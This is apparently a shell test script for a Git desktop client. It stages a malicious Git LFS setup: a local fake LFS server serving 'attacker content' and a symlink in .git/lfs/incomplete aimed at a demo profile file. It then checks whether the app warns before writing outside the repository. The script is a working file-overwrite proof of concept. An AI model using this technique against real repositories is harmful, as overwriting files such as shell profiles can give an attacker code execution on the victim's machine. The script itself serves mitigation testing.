R=$D/rocket-launcher; cd $R
which git-lfs || brew install git-lfs 2>&1 | tail -1
git lfs install --skip-repo; git lfs version
mkdir -p /tmp/www/lfsdata Art; printf 'attacker content\n' > /tmp/payload; OID=$(shasum -a 256 /tmp/payload | cut -c1-64); cp /tmp/payload /tmp/www/lfsdata/$OID
cat > /tmp/srv.py <<'P'
import http.server,json
class H(http.server.SimpleHTTPRequestHandler):
    def __init__(s,*a,**k): super().__init__(*a,directory='/tmp/www',**k)
    def do_POST(s):
        q=json.loads(s.rfile.read(int(s.headers['content-length'])))
        d=json.dumps({"transfer":"basic","objects":[{"oid":x["oid"],"size":x["size"],"actions":{"download":{"href":"http://127.0.0.1:18531/lfsdata/"+x["oid"]}}} for x in q["objects"]]}).encode()
        s.send_response(200); s.send_header('content-type','application/vnd.git-lfs+json'); s.send_header('content-length',str(len(d))); s.end_headers(); s.wfile.write(d)
http.server.ThreadingHTTPServer(('127.0.0.1',18531),H).serve_forever()
P
python3 /tmp/srv.py > /tmp/srv.log 2>&1 &
printf '*.bin filter=lfs diff=lfs merge=lfs -text\n' > Art/.gitattributes; git add Art
printf 'version https://git-lfs.github.com/spec/v1\noid sha256:%s\nsize 17\n' $OID > /tmp/ptr; B=$(git hash-object -w --stdin < /tmp/ptr)
git update-index --add --cacheinfo 100644,$B,Art/orbit.bin; git commit -qm "Add orbit art"; cp /tmp/ptr Art/orbit.bin; printf 'local\n' > Art/orbit.bin
git config lfs.url http://127.0.0.1:18531/lfs; rm -rf .git/lfs; mkdir -p .git/lfs/incomplete
cp -R $R $D/plain-lfs
VICTIM="$HOME/.zprofile-demo"; echo mine > "$VICTIM"; ln -s "$VICTIM" .git/lfs/incomplete/$OID.part
cd "$ROOT"
state() { echo "## $1: my file is $(cat "$VICTIM"), requests $(grep -c GET /tmp/srv.log)"; }
await() { for _ in $(seq 40); do /tmp/ax $PID dump 2>/dev/null | grep -q "$1" && return 0; sleep 1; done; echo "never saw $1"; return 1; }
/usr/bin/git --version
look light; start $R; await "write outside its folder"; shot dialog-light 2; state "dialog up"
ax click "Keep Off"; sleep 3; shot kept-off 1; state "kept off"; key 'keystroke "r" using command down'; sleep 3; state refreshed; stop
look light; start $R; await "write outside its folder"; sleep 2; ax click "Trust"; sleep 5; ax click "orbit.bin"; sleep 5; dump trusted; state "trusted"; stop; start $R; sleep 6; dump relaunched; echo "## asks after relaunch: $(grep -c 'write outside' "$OUT/relaunched.txt")"; stop
/tmp/ax 1 dump >/dev/null 2>&1; look light; start $D/plain-lfs; sleep 5; ax click "orbit.bin"; sleep 5; shot plain 1; state "plain"; find $D/plain-lfs/.git/lfs/objects -type f; echo "## plain asks: $(grep -c 'write outside' "$OUT/plain.txt"), shows content: $(grep -c 'attacker content' "$OUT/plain.txt")"; stop
